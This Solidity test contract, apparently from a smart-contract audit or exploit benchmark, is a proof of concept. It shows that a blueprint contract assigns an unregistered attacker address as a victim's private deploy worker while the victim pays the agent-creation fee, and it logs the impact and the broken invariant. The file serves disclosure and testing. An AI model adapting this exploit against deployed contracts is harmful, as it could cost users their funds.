// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_467_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xB0B);
        address victim = address(0xCAFE);
        uint256 cost = 100e18;

        // Admin setup: enable mockToken and set create-agent cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        // Attacker is not registered as a worker.
        assertEq(blueprint.getWorkerPublicKey(attacker).length, 0);
        assertEq(blueprint.getWorkerAddresses().length, 0);

        string memory proposal = "base64Proposal";
        string memory server = "server";

        // 1) Unregistered privateWorkerAddress is accepted in a private deployment request.
        bytes32 project1 = bytes32(uint256(1));
        vm.prank(victim);
        bytes32 req1 = blueprint.createProjectIDAndPrivateDeploymentRequest(project1, proposal, attacker, server);

        (, address assigned1) = blueprint.requestDeploymentStatus(req1);
        assertEq(assigned1, attacker);
        assertEq(blueprint.getLatestDeploymentRequestID(victim), req1);

        // 2) Victim pays for agent creation while attacker remains the unregistered private worker.
        bytes32 project2 = bytes32(uint256(2));
        mockToken.mint(victim, cost);
        vm.prank(victim);
        mockToken.approve(address(blueprint), cost);

        uint256 victimBefore = mockToken.balanceOf(victim);
        address feeWallet = blueprint.feeCollectionWalletAddress();
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        vm.prank(victim);
        bytes32 req2 = blueprint.createAgentWithToken(project2, proposal, attacker, server, address(mockToken));

        (, address assigned2) = blueprint.requestDeploymentStatus(req2);
        assertEq(assigned2, attacker);
        assertEq(mockToken.balanceOf(victim), victimBefore - cost);
        assertEq(mockToken.balanceOf(feeWallet), feeBefore + cost);

        _impact("victim_loss", cost);
        _impact("funds_at_risk", cost);
        _impact("attacker_gain", 0);
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        emit log_named_string(
            "broken_invariant",
            "unregistered privateWorkerAddress accepted and assigned as deploy worker"
        );
    }
}
